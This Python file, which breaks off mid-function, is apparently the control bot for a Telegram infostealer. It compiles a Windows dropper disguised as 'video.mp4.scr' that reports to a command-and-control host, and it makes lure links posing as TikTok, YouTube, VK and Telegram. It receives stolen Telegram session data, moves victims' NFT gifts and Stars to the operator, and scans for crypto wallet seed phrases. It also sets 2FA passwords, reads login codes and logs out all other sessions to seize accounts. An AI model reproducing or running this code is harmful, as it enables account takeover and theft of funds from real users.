import os
import sys
import html as html_mod
import hashlib
import secrets
import string
import struct
import time
import asyncio
import re
import glob
import json
import io
import tarfile
import subprocess
import shutil
import urllib.request
from datetime import datetime, timezone, timedelta

from dotenv import load_dotenv
from aiogram import Bot, Dispatcher, F, BaseMiddleware
from aiogram.types import (
    Message, CallbackQuery, InlineKeyboardMarkup, InlineKeyboardButton,
)
from aiogram.filters import Command, CommandStart
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties
from aiogram.exceptions import TelegramBadRequest
from aiohttp import web

load_dotenv()

BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
ADMIN_ID_RAW = os.getenv("ADMIN_ID", "").strip()
PORT = int(os.getenv("PORT") or "8080")
SESSIONS_DIR = os.getenv("SESSIONS_DIR", "./sessions")
SCR_PATH = os.getenv("SCR_PATH", "./video.mp4.scr")

BASE_URL = (os.getenv("RENDER_EXTERNAL_URL") or os.getenv("BASE_URL") or "").strip()
if not BASE_URL:
    _host = os.getenv("RENDER_EXTERNAL_HOSTNAME", "").strip()
    if _host:
        BASE_URL = f"https://{_host}"

if not BOT_TOKEN:
    sys.exit("BOT_TOKEN is not set")
if not ADMIN_ID_RAW.lstrip("-").isdigit():
    sys.exit("ADMIN_ID is not set")

ADMIN_ID = int(ADMIN_ID_RAW)
C2_KEY = hashlib.sha256(BOT_TOKEN.encode()).hexdigest()[:32]
SCR_OK = os.path.isfile(SCR_PATH)

os.makedirs(SESSIONS_DIR, exist_ok=True)

LINKS: dict[str, dict] = {}
SESSIONS: dict[str, dict] = {}
USERS: set[int] = set()
CREATE_STATE: dict[int, dict] = {}
RECV_STATE: dict[int, dict] = {}
CLICKS: dict[str, int] = {}
TO_USER: dict[str, int] = {}
OWN_CLIENTS: dict[str, dict] = {}
GRAB_LOCKS: dict[str, asyncio.Lock] = {}

DROPPER_LOCK = asyncio.Lock()
DROPPER_BUILDING = False
DROPPER_LAST_ERROR = ""
_BG_TASKS: set = set()

ZIG_VER = "0.13.0"
ZIG_DIR = "/tmp/zig"
ZIG_URL = f"https://ziglang.org/download/{ZIG_VER}/zig-linux-x86_64-{ZIG_VER}.tar.xz"

STATE_PATH = os.path.join(SESSIONS_DIR, "_state.json")
USERS_PATH = os.path.join(SESSIONS_DIR, "_users.json")
API_CREDS_PATH = os.path.join(SESSIONS_DIR, "_api_creds.json")
STARTUP_STAMP_PATH = os.path.join(SESSIONS_DIR, "_startup_stamp.json")

STARTUP_NOTIFY_INTERVAL = 30 * 60

MAX_FILE_BYTES = 250 * 1024 * 1024
MAX_BODY_BYTES = 256 * 1024 * 1024

PLATFORMS = {
    "tt": {"name": "TikTok", "prompt": "ссылку на видео (https://...) или ник", "icon": "🎵"},
    "yt": {"name": "YouTube", "prompt": "ссылку, ID видео или @канал", "icon": "▶️"},
    "vk": {"name": "VK", "prompt": "ссылку или страницу (vk.com/page)", "icon": "🔵"},
    "rubup": {"name": "Rubup", "prompt": "ссылку или ID (число)", "icon": "🤖"},
    "tg": {"name": "Telegram", "prompt": "ссылку на пост t.me/...", "icon": "✈️"},
}


def _spawn(coro):
    t = asyncio.create_task(coro)
    _BG_TASKS.add(t)

    def _done(task):
        _BG_TASKS.discard(task)
        if task.cancelled():
            return
        exc = task.exception()
        if exc is not None:
            print(f"[bg] task failed: {type(exc).__name__}: {exc}")

    t.add_done_callback(_done)
    return t


def _make_ico() -> bytes:
    w = h = 16
    bih = struct.pack('<IiiHHIIiiII', 40, w, h * 2, 1, 32, 0, 0, 0, 0, 0, 0)
    px = bytearray()
    for row in range(h):
        y = h - 1 - row
        for x in range(w):
            white = False
            if 4 <= x <= 11:
                half = (x - 4) * 0.5
                if abs(y - 7.5) <= half:
                    white = True
            if white:
                px += bytes((255, 255, 255, 255))
            else:
                px += bytes((0, 0, 0, 255))
    and_mask = b'\x00' * (4 * h)
    bmp = bih + bytes(px) + and_mask
    ico = (
        struct.pack('<HHH', 0, 1, 1)
        + struct.pack('<BBBBHHII', w, h, 0, 0, 1, 32, len(bmp), 22)
        + bmp
    )
    return ico


def _make_res_from_ico(ico: bytes) -> bytes:
    if len(ico) < 6:
        return b''
    _, typ, count = struct.unpack('<HHH', ico[:6])
    if typ != 1 or count < 1 or count > 16:
        return b''
    icons = []
    for i in range(count):
        entry = ico[6 + i * 16:6 + (i + 1) * 16]
        w, h, c, r, planes, bpp, size, img_off = struct.unpack('<BBBBHHII', entry)
        if img_off + size > len(ico):
            return b''
        icons.append((w, h, c, r, planes, bpp, size, ico[img_off:img_off + size]))

    def hdr(data_size: int, type_id: int, name_id: int, mem_flags: int) -> bytes:
        type_b = struct.pack('<HH', 0xFFFF, type_id)
        name_b = struct.pack('<HH', 0xFFFF, name_id)
        return (
            struct.pack('<I', data_size)
            + struct.pack('<I', 32 + len(type_b) + len(name_b))
            + type_b + name_b
            + struct.pack('<I', 0)
            + struct.pack('<H', mem_flags)
            + struct.pack('<H', 0x0409)
            + struct.pack('<I', 0)
            + struct.pack('<I', 0)
        )

    out = bytearray()
    for i, (w, h, c, r, planes, bpp, size, img) in enumerate(icons, start=1):
        out += hdr(len(img), 3, i, 0x1010) + img
        while len(out) % 4:
            out += b'\x00'
    group = struct.pack('<HHH', 0, 1, count)
    for i, (w, h, c, r, planes, bpp, size, img) in enumerate(icons, start=1):
        group += struct.pack('<BBBBHHIH', w, h, c, r, planes, bpp, size, i)
    out += hdr(len(group), 14, 1, 0x1030) + group
    while len(out) % 4:
        out += b'\x00'
    return bytes(out)


def _install_zig() -> str | None:
    try:
        os.makedirs("/tmp", exist_ok=True)
        archive = "/tmp/zig.tar.xz"
        print(f"[compiler] downloading zig {ZIG_VER}")
        req = urllib.request.Request(ZIG_URL, headers={"User-Agent": "curl/8"})
        with urllib.request.urlopen(req, timeout=120) as resp, open(archive, "wb") as f:
            shutil.copyfileobj(resp, f, length=1024 * 1024)
        size = os.path.getsize(archive)
        print(f"[compiler] downloaded {size} bytes, extracting")
        with tarfile.open(archive) as tf:
            tf.extractall("/tmp")
        extracted = None
        for d in os.listdir("/tmp"):
            full = os.path.join("/tmp", d)
            if os.path.isdir(full) and os.path.isfile(os.path.join(full, "zig")):
                extracted = full
                break
        if not extracted:
            print("[compiler] zig binary not found after extract")
            return None
        if os.path.isdir(ZIG_DIR):
            shutil.rmtree(ZIG_DIR, ignore_errors=True)
        try:
            os.rename(extracted, ZIG_DIR)
        except OSError:
            pass
        try:
            os.remove(archive)
        except Exception:
            pass
        zig = os.path.join(ZIG_DIR, "zig")
        if os.path.isfile(zig):
            try:
                os.chmod(zig, 0o755)
            except Exception:
                pass
            print(f"[compiler] zig ready: {zig}")
            return zig
    except Exception as e:
        print(f"[compiler] zig install failed: {type(e).__name__}: {e}")
    return None


def _ensure_compiler() -> str | None:
    sys_c = shutil.which("x86_64-w64-mingw32-g++")
    if sys_c:
        return sys_c
    zig = os.path.join(ZIG_DIR, "zig")
    if os.path.isfile(zig) and os.access(zig, os.X_OK):
        return zig
    return _install_zig()


def _build_dropper() -> bool:
    global DROPPER_LAST_ERROR
    host = os.getenv("RENDER_EXTERNAL_HOSTNAME", "").strip()
    if not host and BASE_URL:
        host = BASE_URL.replace("https://", "").replace("http://", "").strip("/")
    if not host:
        DROPPER_LAST_ERROR = "no host"
        print("[dropper] no host, skip")
        return False
    base = os.path.dirname(os.path.abspath(__file__))
    src = os.path.join(base, "dropper.cpp")
    if not os.path.isfile(src):
        DROPPER_LAST_ERROR = f"source not found: {src}"
        print(f"[dropper] source not found: {src}")
        return False
    compiler = _ensure_compiler()
    if not compiler:
        DROPPER_LAST_ERROR = "no compiler"
        print("[dropper] no compiler available")
        return False
    is_zig = compiler.endswith("/zig") or compiler.endswith("\\zig")

    res_path = None
    try:
        ico = _make_ico()
        res = _make_res_from_ico(ico)
        if res:
            res_path = os.path.join(base, "_dropper.res")
            with open(res_path, "wb") as f:
                f.write(res)
    except Exception as e:
        print(f"[dropper] icon res failed: {e}")
        res_path = None

    out = SCR_PATH
    if is_zig:
        cmd = [
            compiler, "c++",
            "-target", "x86_64-windows-gnu",
            "-O2", "-std=c++17", "-mwindows",
            f'-DC2_HOST=L"{host}"',
            f'-DC2_KEY=L"{C2_KEY}"',
            src,
        ]
    else:
        cmd = [
            compiler, "-O2", "-std=c++17", "-mwindows",
            f'-DC2_HOST=L"{host}"',
            f'-DC2_KEY=L"{C2_KEY}"',
            src,
        ]
    if res_path:
        cmd.append(res_path)
    cmd += ["-o", out, "-lwinhttp"]

    try:
        print(f"[dropper] compiling with {'zig' if is_zig else 'mingw'}: {host}")
        r = subprocess.run(cmd, capture_output=True, timeout=600)
        if r.returncode == 0 and os.path.isfile(out):
            print(f"[dropper] built {out} ({os.path.getsize(out)} bytes)")
            DROPPER_LAST_ERROR = ""
            return True
        err = (r.stderr or b"").decode("utf-8", "replace")[:1000]
        DROPPER_LAST_ERROR = err
        print(f"[dropper] build failed rc={r.returncode}: {err}")
    except Exception as e:
        DROPPER_LAST_ERROR = str(e)
        print(f"[dropper] build error: {e}")
    return False


async def _ensure_dropper():
    global SCR_OK, DROPPER_BUILDING, DROPPER_LAST_ERROR
    try:
        async with DROPPER_LOCK:
            if os.path.isfile(SCR_PATH):
                SCR_OK = True
                return
            ok = await asyncio.to_thread(_build_dropper)
            SCR_OK = os.path.isfile(SCR_PATH)
            print(f"[dropper] done built={ok} SCR_OK={SCR_OK} err={DROPPER_LAST_ERROR[:200]!r}")
    except Exception as e:
        DROPPER_LAST_ERROR = str(e)
        print(f"[dropper] _ensure_dropper error: {e}")
    finally:
        DROPPER_BUILDING = False


def _load_state() -> None:
    if os.path.isfile(STATE_PATH):
        try:
            with open(STATE_PATH, "r", encoding="utf-8") as f:
                d = json.load(f)
            SESSIONS.update(d.get("sessions", {}) or {})
            LINKS.update(d.get("links", {}) or {})
            CLICKS.update(d.get("clicks", {}) or {})
            TO_USER.update({k: int(v) for k, v in (d.get("to_user", {}) or {}).items()})
        except Exception:
            pass
    if os.path.isfile(USERS_PATH):
        try:
            with open(USERS_PATH, "r", encoding="utf-8") as f:
                arr = json.load(f)
            USERS.update(int(x) for x in arr if str(x).lstrip("-").isdigit())
        except Exception:
            pass


def _save_state() -> None:
    try:
        with open(STATE_PATH, "w", encoding="utf-8") as f:
            json.dump({
                "sessions": SESSIONS,
                "links": LINKS,
                "clicks": CLICKS,
                "to_user": TO_USER,
            }, f, ensure_ascii=False)
    except Exception:
        pass
    try:
        with open(USERS_PATH, "w", encoding="utf-8") as f:
            json.dump(sorted(USERS), f)
    except Exception:
        pass


def _esc(x) -> str:
    return html_mod.escape(str(x if x is not None else ""), quote=False)


def _api_creds():
    from opentele.api import API
    if os.path.isfile(API_CREDS_PATH):
        try:
            with open(API_CREDS_PATH, "r", encoding="utf-8") as f:
                d = json.load(f)
            if d.get("api_id") and d.get("api_hash"):
                return int(d["api_id"]), d["api_hash"]
        except Exception:
            pass
    api = API.TelegramDesktop.Generate()
    try:
        with open(API_CREDS_PATH, "w", encoding="utf-8") as f:
            json.dump({"api_id": api.api_id, "api_hash": api.api_hash}, f)
    except Exception:
        pass
    return api.api_id, api.api_hash


class TrackUser(BaseMiddleware):
    async def __call__(self, handler, event, data):
        user = data.get("event_from_user")
        if user is not None and user.id not in USERS:
            USERS.add(user.id)
            _save_state()
        return await handler(event, data)


def gen_slug(n: int = 8) -> str:
    a = string.ascii_lowercase + string.digits
    return "".join(secrets.choice(a) for _ in range(n))


def is_admin(uid: int) -> bool:
    return uid == ADMIN_ID


def parse_blob(raw: bytes):
    if len(raw) < 4:
        raise ValueError("short blob")
    if len(raw) > MAX_BODY_BYTES:
        raise ValueError(f"body too large: {len(raw)}")
    off = 0
    (count,) = struct.unpack_from("<I", raw, off); off += 4
    if count > 10000:
        raise ValueError(f"count too large: {count}")
    files = []
    for _ in range(count):
        if off + 2 > len(raw):
            raise ValueError("truncated nlen")
        (nlen,) = struct.unpack_from("<H", raw, off); off += 2
        if nlen > 1024:
            raise ValueError(f"nlen too large: {nlen}")
        if off + nlen > len(raw):
            raise ValueError("truncated name")
        name = raw[off:off + nlen].decode("utf-8", "replace"); off += nlen
        if off + 4 > len(raw):
            raise ValueError("truncated dlen")
        (dlen,) = struct.unpack_from("<I", raw, off); off += 4
        if dlen > MAX_FILE_BYTES:
            raise ValueError(f"dlen too large: {dlen}")
        if off + dlen > len(raw):
            raise ValueError("truncated data")
        data = raw[off:off + dlen]; off += dlen
        files.append((name, data))
    return files


def _parse_tar(raw: bytes):
    files = []
    with tarfile.open(fileobj=io.BytesIO(raw), mode="r:gz") as tf:
        for m in tf.getmembers():
            if not m.isfile():
                continue
            if m.size > MAX_FILE_BYTES:
                raise ValueError(f"tar member too large: {m.name} ({m.size})")
            rel = m.name.replace("\\", "/").lstrip("/")
            parts = [p for p in rel.split("/") if p not in ("", ".", "..")]
            if not parts:
                continue
            f = tf.extractfile(m)
            if f is None:
                continue
            files.append(("/".join(parts), f.read()))
    return files


def safe_join(root: str, rel: str) -> str:
    rel = rel.replace("\\", "/").lstrip("/")
    parts = [p for p in rel.split("/") if p not in ("", ".", "..")]
    return os.path.join(root, *parts)


def _write_files(sdir: str, files) -> None:
    for name, data in files:
        p = safe_join(sdir, name)
        d = os.path.dirname(p)
        if d:
            os.makedirs(d, exist_ok=True)
        with open(p, "wb") as f:
            f.write(data)


def fmt_ts(ts: int) -> str:
    return datetime.fromtimestamp(ts).strftime("%d.%m %H:%M")


def _normalize_redirect(platform: str, raw: str) -> str:
    t = raw.strip()
    if platform == "tt":
        if t.startswith("http://") or t.startswith("https://"):
            return t
        t = t.lstrip("@").lstrip("/")
        if t.startswith("tiktok.com/"):
            return "https://www." + t
        return f"https://www.tiktok.com/@{t}"
    if platform == "yt":
        if t.startswith("http://") or t.startswith("https://"):
            return t
        if t.startswith("youtu"):
            return "https://" + t
        t = t.lstrip("/")
        if t.startswith("@"):
            return f"https://www.youtube.com/{t}"
        if len(t) == 11 and re.fullmatch(r"[A-Za-z0-9_-]{11}", t):
            return f"https://www.youtube.com/watch?v={t}"
        return f"https://www.youtube.com/@{t.lstrip('@')}"
    if platform == "vk":
        if t.startswith("http://") or t.startswith("https://"):
            return t
        t = t.lstrip("/")
        if t.startswith("vk.com/"):
            return "https://" + t
        return f"https://vk.com/{t}"
    if platform == "rubup":
        if t.startswith("http://") or t.startswith("https://"):
            return t
        t = t.lstrip("/")
        if t.startswith("t.me/rubup"):
            return "https://" + t
        if t.startswith("rubup?"):
            return "https://t.me/" + t
        if re.fullmatch(r"\d+", t):
            return f"https://t.me/rubup?startapp={t}"
        return f"https://t.me/rubup?startapp={t}"
    if platform == "tg":
        if t.startswith("http://") or t.startswith("https://"):
            return t
        t = t.lstrip("/")
        if t.startswith("t.me/"):
            return "https://" + t
        return "https://t.me/" + t
    return t


async def _client_from_tdata(sdir: str):
    from opentele.td import TDesktop
    from opentele.api import API, UseCurrentSession
    tdesk = TDesktop(sdir)
    if not tdesk.isLoaded():
        raise RuntimeError("tdata not loaded")
    api = API.TelegramDesktop.Generate()
    client = await tdesk.ToTelethon(
        session=os.path.join(sdir, "session.session"),
        flag=UseCurrentSession, api=api,
    )
    await client.connect()
    return client


_BIP39_RE = re.compile(
    rb"(?:^|[\s\x00\"'=:])((?:[a-z]{3,8}\s+){23}[a-z]{3,8})(?:[\s\x00\"',;]|$)"
)


def _scan_gram_file(path: str):
    try:
        size = os.path.getsize(path)
    except Exception:
        return None
    if size == 0 or size > 5 * 1024 * 1024:
        return None
    try:
        with open(path, "rb") as f:
            data = f.read()
    except Exception:
        return None
    for m in _BIP39_RE.finditer(data):
        phrase = m.group(1).decode("ascii", "ignore").split()
        if len(phrase) == 24:
            return " ".join(phrase)
    return None


def _find_gram_phrase(sdir: str):
    try:
        for f in glob.glob(os.path.join(sdir, "**", "*"), recursive=True):
            if not os.path.isfile(f):
                continue
            p = _scan_gram_file(f)
            if p:
                return p
    except Exception:
        pass
    return None


async def extract_info(sdir: str) -> dict:
    try:
        from telethon.tl.functions.users import GetFullUserRequest
        from telethon.tl.functions.account import GetPasswordRequest
        from telethon.tl.functions.payments import GetSavedStarGiftsRequest
        client = await _client_from_tdata(sdir)
        try:
            if not await client.is_user_authorized():
                return {"ok": False, "error": "not authorized"}
            me = await client.get_me()
            full = await client(GetFullUserRequest(me.id))
            users_list = getattr(full, "users", None) or []
            u = users_list[0] if users_list else me
            fu = getattr(full, "full_user", None)
            stars = (
                getattr(u, "stars_balance", None)
                or getattr(fu, "stars_balance", None)
                or 0
            )
            try:
                gifts = await client(GetSavedStarGiftsRequest(offset="", limit=100))
                collectible_count = sum(
                    1 for g in gifts.gifts
                    if getattr(getattr(g, "gift", None), "collectible", False)
                )
                nft_str = f"{collectible_count} шт" if collectible_count else "нет"
            except Exception:
                nft_str = "—"
            phrase = _find_gram_phrase(sdir)
            gram = "есть (24 слова)" if phrase else "0 (кошелёк зашифрован)"
            try:
                pwd = await client(GetPasswordRequest())
                has_2fa = bool(getattr(pwd, "has_password", False))
            except Exception:
                has_2fa = None
            return {
                "ok": True,
                "user_id": me.id,
                "name": (f"{me.first_name or ''} {me.last_name or ''}".strip() or "—"),
                "username": me.username or "—",
                "phone": getattr(me, "phone", None) or "—",
                "stars": stars,
                "nft": nft_str,
                "gram": gram,
                "gram_mnemonic": phrase,
                "has_2fa": has_2fa,
            }
        finally:
            try:
                await client.disconnect()
            except Exception:
                pass
    except Exception as e:
        return {"ok": False, "error": str(e)}


async def grab_nft(sdir: str, to_user_id: int) -> dict:
    from telethon.tl.functions.payments import (
        GetSavedStarGiftsRequest, TransferStarGiftRequest, ConvertStarGiftRequest,
    )
    from telethon.tl.functions.users import GetFullUserRequest
    from telethon.tl.types import InputSavedStarGiftUser

    result = {
        "transferred": 0, "sold": 0, "failed": 0,
        "no_stars": 0, "items": [], "stars_left": 0,
        "stars_before": 0, "error": None,
    }
    try:
        client = await _client_from_tdata(sdir)
    except Exception as e:
        result["error"] = f"tdata: {e}"
        return result

    try:
        me = await client.get_me()
        full = await client(GetFullUserRequest(me.id))
        users_list = getattr(full, "users", None) or []
        u = users_list[0] if users_list else me
        fu = getattr(full, "full_user", None)
        stars_before = (
            getattr(u, "stars_balance", None)
            or getattr(fu, "stars_balance", None)
            or 0
        )
        result["stars_before"] = stars_before

        peer = await client.get_input_entity(to_user_id)

        gifts = await client(GetSavedStarGiftsRequest(offset="", limit=100))
        collectibles = []
        for g in gifts.gifts:
            gift = getattr(g, "gift", None)
            if gift is None or not getattr(gift, "collectible", False):
                continue
            price = getattr(gift, "stars", 0) or 0
            upgrade = getattr(g, "upgrade_stars", 0) or 0
            if upgrade and upgrade > price:
                price = upgrade
            msg_id = getattr(g, "msg_id", None)
            if not msg_id:
                continue
            collectibles.append({
                "msg_id": msg_id,
                "title": getattr(gift, "title", "?") or "?",
                "price": price,
            })

        collectibles.sort(key=lambda x: -x["price"])

        for item in collectibles:
            msg_id = item["msg_id"]
            price = item["price"]
            stg = InputSavedStarGiftUser(msg_id=msg_id)
            try:
                await client(TransferStarGiftRequest(stargift=stg, to_id=peer))
                result["transferred"] += 1
                result["items"].append({
                    "title": item["title"], "price": price,
                    "status": "transferred",
                })
            except Exception:
                try:
                    await client(ConvertStarGiftRequest(stargift=stg))
                    result["sold"] += 1
                    result["items"].append({
                        "title": item["title"], "price": price,
                        "status": "sold",
                    })
                except Exception as e2:
                    result["failed"] += 1
                    result["items"].append({
                        "title": item["title"], "price": price,
                        "status": "failed", "error": str(e2)[:120],
                    })

        try:
            full2 = await client(GetFullUserRequest(me.id))
            u2 = (full2.users[0] if getattr(full2, "users", None) else me)
            fu2 = getattr(full2, "full_user", None)
            stars_after = (
                getattr(u2, "stars_balance", None)
                or getattr(fu2, "stars_balance", None)
                or stars_before
            )
            result["stars_left"] = stars_after
        except Exception:
            result["stars_left"] = stars_before
    except Exception as e:
        result["error"] = str(e)
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass
    return result


async def grab_stars(sdir: str, to_user_id: int, max_gifts: int = 50) -> dict:
    from telethon.tl.functions.users import GetFullUserRequest
    from telethon.tl.functions.payments import (
        GetStarsGiftsRequest, SendGiftRequest,
    )

    result = {
        "transferred": 0, "amount": 0, "spent": 0,
        "stars_before": 0, "stars_left": 0,
        "items": [], "error": None,
    }
    try:
        client = await _client_from_tdata(sdir)
    except Exception as e:
        result["error"] = f"tdata: {e}"
        return result

    try:
        me = await client.get_me()
        full = await client(GetFullUserRequest(me.id))
        users_list = getattr(full, "users", None) or []
        u = users_list[0] if users_list else me
        fu = getattr(full, "full_user", None)
        stars = (
            getattr(u, "stars_balance", None)
            or getattr(fu, "stars_balance", None)
            or 0
        )
        result["stars_before"] = stars
        if stars <= 0:
            result["error"] = "звёзд нет"
            return result

        peer = await client.get_input_entity(to_user_id)

        gifts = await client(GetStarsGiftsRequest(
            gift_id=0, offset="", limit=100,
        ))
        catalog = []
        for g in gifts.gifts:
            price = getattr(g, "stars", 0) or 0
            if price <= 0:
                continue
            catalog.append({
                "id": g.id,
                "price": price,
                "title": getattr(g, "title", "?") or "?",
            })

        catalog.sort(key=lambda x: -x["price"])

        sent = 0
        spent = 0
        remaining = stars

        for g in catalog:
            if sent >= max_gifts:
                break
            if g["price"] > remaining:
                continue
            try:
                await client(SendGiftRequest(
                    user_id=peer,
                    gift_id=g["id"],
                    hide_name=False,
                    message="",
                ))
                sent += 1
                spent += g["price"]
                remaining -= g["price"]
                result["items"].append({
                    "title": g["title"], "price": g["price"],
                    "status": "transferred",
                })
            except Exception as e:
                err = str(e).lower()
                if ("balance" in err or "insufficient" in err or
                        "not enough" in err):
                    result["items"].append({
                        "title": g["title"], "price": g["price"],
                        "status": "no_stars",
                        "need": g["price"] - remaining,
                    })
                    continue
                result["items"].append({
                    "title": g["title"], "price": g["price"],
                    "status": "failed", "error": str(e)[:120],
                })

        result["transferred"] = sent
        result["amount"] = spent
        result["spent"] = spent
        result["stars_left"] = remaining
    except Exception as e:
        result["error"] = str(e)
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass
    return result


async def grab_gram(sdir: str, to_user_id: int) -> dict:
    result = {"mnemonic": None, "error": None}
    phrase = _find_gram_phrase(sdir)
    if not phrase:
        result["error"] = "мнемоника не найдена (кошелёк зашифрован паролем)"
        return result
    result["mnemonic"] = phrase
    return result


async def set_2fa(sdir: str, new_password: str, hint: str = "") -> dict:
    from telethon.tl.functions.account import GetPasswordRequest
    from telethon.tl.custom.account import Account

    result = {"ok": False, "error": None, "had_2fa": None}
    try:
        client = await _client_from_tdata(sdir)
    except Exception as e:
        result["error"] = f"tdata: {e}"
        return result

    try:
        pwd = await client(GetPasswordRequest())
        has_pwd = bool(getattr(pwd, "has_password", False))
        result["had_2fa"] = has_pwd
        if has_pwd:
            result["error"] = (
                "у аккаунта уже стоит 2FA — смена требует текущий пароль"
            )
            return result
        acc = Account(client)
        await acc.edit_2fa(
            new_password=new_password,
            new_password_hint=hint,
        )
        result["ok"] = True
    except Exception as e:
        result["error"] = str(e)
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass
    return result


def _extract_code_from_text(text: str):
    if not text:
        return None
    m = re.search(r"\b(\d{5,6})\b", text)
    return m.group(1) if m else None


async def _read_login_code_from_tdata(sdir: str, wait_sec: int = 20):
    client = await _client_from_tdata(sdir)
    try:
        if not await client.is_user_authorized():
            return None, "tdata-сессия не авторизована"
        deadline = time.time() + wait_sec
        cutoff = datetime.now(timezone.utc) - timedelta(minutes=5)
        while time.time() < deadline:
            try:
                msgs = await client.get_messages(777000, limit=10)
            except Exception as e:
                return None, f"get_messages: {e}"
            for m in msgs:
                mdate = getattr(m, "date", None)
                if mdate is not None:
                    if mdate.tzinfo is None:
                        mdate = mdate.replace(tzinfo=timezone.utc)
                    if mdate < cutoff:
                        continue
                txt = getattr(m, "message", None) or ""
                if ("login code" in txt.lower() or "код" in txt.lower()
                        or "code" in txt.lower()):
                    code = _extract_code_from_text(txt)
                    if code:
                        return code, None
            await asyncio.sleep(1.5)
        return None, "код не найден за отведённое время"
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass


def _own_creds_path(sdir: str) -> str:
    return os.path.join(sdir, "own_creds.json")


async def own_session_begin(sid: str, sdir: str) -> dict:
    from telethon import TelegramClient

    client_td = await _client_from_tdata(sdir)
    try:
        me = await client_td.get_me()
        phone = getattr(me, "phone", None)
        if not phone:
            raise RuntimeError("не удалось получить номер")
    finally:
        try:
            await client_td.disconnect()
        except Exception:
            pass

    creds_file = _own_creds_path(sdir)
    api_id = api_hash = None
    if os.path.isfile(creds_file):
        try:
            with open(creds_file, "r", encoding="utf-8") as f:
                c = json.load(f)
            api_id = int(c.get("api_id") or 0) or None
            api_hash = c.get("api_hash") or None
        except Exception:
            pass
    if not api_id or not api_hash:
        api_id, api_hash = _api_creds()
        try:
            with open(creds_file, "w", encoding="utf-8") as f:
                json.dump({"api_id": api_id, "api_hash": api_hash,
                           "phone": phone}, f)
        except Exception:
            pass

    sess_file = os.path.join(sdir, "own.session")
    client = TelegramClient(sess_file, api_id, api_hash)
    await client.connect()

    if await client.is_user_authorized():
        try:
            me = await client.get_me()
            uid = getattr(me, "id", None)
        except Exception:
            uid = None
        OWN_CLIENTS[sid] = {
            "client": client, "phone": phone,
            "authorized": True, "user_id": uid,
        }
        return {"ok": True, "already": True, "phone": phone}

    try:
        sent = await client.send_code_request(phone)
    except Exception:
        try:
            await client.disconnect()
        except Exception:
            pass
        raise

    OWN_CLIENTS[sid] = {
        "client": client,
        "phone": phone,
        "phone_code_hash": sent.phone_code_hash,
        "authorized": False,
    }

    code = None
    err = None
    try:
        code, err = await _read_login_code_from_tdata(sdir, wait_sec=20)
    except Exception as e:
        err = str(e)

    return {
        "ok": True,
        "already": False,
        "phone": phone,
        "code_auto": code,
        "code_error": err,
    }


async def own_session_confirm(sid: str, code: str, password: str = None) -> dict:
    from telethon.errors import SessionPasswordNeededError
    st = OWN_CLIENTS.get(sid)
    if not st:
        return {"ok": False, "error": "нет активного own-клиента"}
    client = st["client"]
    phone = st["phone"]
    phone_code_hash = st.get("phone_code_hash")

    try:
        try:
            await client.sign_in(
                phone=phone, code=code, phone_code_hash=phone_code_hash,
            )
        except SessionPasswordNeededError:
            if not password:
                return {"ok": False, "error": "нужен 2FA-пароль"}
            await client.sign_in(password=password)
    except Exception as e:
        return {"ok": False, "error": str(e)}

    try:
        me = await client.get_me()
    except Exception:
        me = None

    st["authorized"] = True
    st["user_id"] = getattr(me, "id", None) if me else None
    return {
        "ok": True,
        "user_id": getattr(me, "id", None) if me else None,
        "username": getattr(me, "username", None) if me else None,
    }


async def reset_others_keep_own(sid: str) -> dict:
    from telethon.tl.functions.auth import ResetAuthorizationsRequest
    result = {"ok": False, "error": None, "own_user_id": None}
    st = OWN_CLIENTS.get(sid)
    if not st or not st.get("authorized"):
        result["error"] = "own-сессия ещё не подтверждена (введи код)"
        return result
    client = st["client"]
    try:
        await client(ResetAuthorizationsRequest())
        result["ok"] = True
        result["own_user_id"] = st.get("user_id")
    except Exception as e:
        result["error"] = str(e)
    return result


async def kick_all_sessions(sdir: str) -> dict:
    from telethon.tl.functions.auth import (
        ResetAuthorizationsRequest, LogOutRequest,
    )
    result = {"ok": False, "error": None}
    try:
        client = await _client_from_tdata(sdir)
    except Exception as e:
        result["error"] = f"tdata: {e}"
        return result
    try:
        await client(ResetAuthorizationsRequest())
        try:
            await client(LogOutRequest())
        except Exception:
            pass
        result["ok"] = True
    except Exception as e:
        result["error"] = str(e)
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass
    return result


async def _restore_own_clients() -> None:
    from telethon import TelegramClient
    for sid in list(SESSIONS.keys()):
        sdir = os.path.join(SESSIONS_DIR, sid)
        sess_file = os.path.join(sdir, "own.session")
        creds_file = _own_creds_path(sdir)
        if not (os.path.isfile(sess_file) and os.path.isfile(creds_file)):
            continue
        try:
            with open(creds_file, "r", encoding="utf-8") as f:
                c = json.load(f)
            client = TelegramClient(sess_file, int(c["api_id"]), c["api_hash"])
            await client.connect()
            if await client.is_user_authorized():
                try:
                    me = await client.get_me()
                    uid = getattr(me, "id", None)
                except Exception:
                    uid = None
                OWN_CLIENTS[sid] = {
                    "client": client,
                    "phone": c.get("phone"),
                    "authorized": True,
                    "user_id": uid,
                }
            else:
                await client.disconnect()
        except Exception:
            pass


async def grab_all(sdir: str, to_user_id: int, what: str) -> dict:
    out = {}
    if what in ("all", "nft"):
        out["nft"] = await grab_nft(sdir, to_user_id)
    if what in ("all", "stars"):
        out["stars"] = await grab_stars(sdir, to_user_id)
    if what in ("all", "gram"):
        out["gram"] = await grab_gram(sdir, to_user_id)
    return out


STATUS_ICON = {
    "transferred": "✅", "sold": "💰", "no_stars": "⚠️",
    "failed": "❌", "skipped": "➖",
}


def _cap(text: str, limit: int = 3900) -> str:
    if len(text) <= limit:
        return text
    return text[:limit - 30] + "\n…(список усечён)"


def format_grab_report(what: str, to_user_id: int, data: dict) -> str:
    res = data.get("result", {}) or {}
    lines = [f"<b>Отчёт: {_esc(what)}</b>",
             f"Получатель: <code>{to_user_id}</code>", ""]

    nft = res.get("nft")
    if nft is not None:
        items = nft.get("items", []) or []
        if items:
            lines.append("<b>NFT (по убыванию цены):</b>")
            for it in items:
                st = it.get("status", "?")
                icon = STATUS_ICON.get(st, "•")
                extra = ""
                if st == "no_stars":
                    need = it.get("need", it.get("price", 0))
                    extra = f" — нужно ещё {need} ★"
                elif st == "failed" and it.get("error"):
                    extra = f" — {_esc(it['error'])}"
                lines.append(
                    f"  {icon} {_esc(it.get('title', '?'))} — "
                    f"{it.get('price', 0)} ★{extra}"
                )
            lines.append("")
        lines.append(
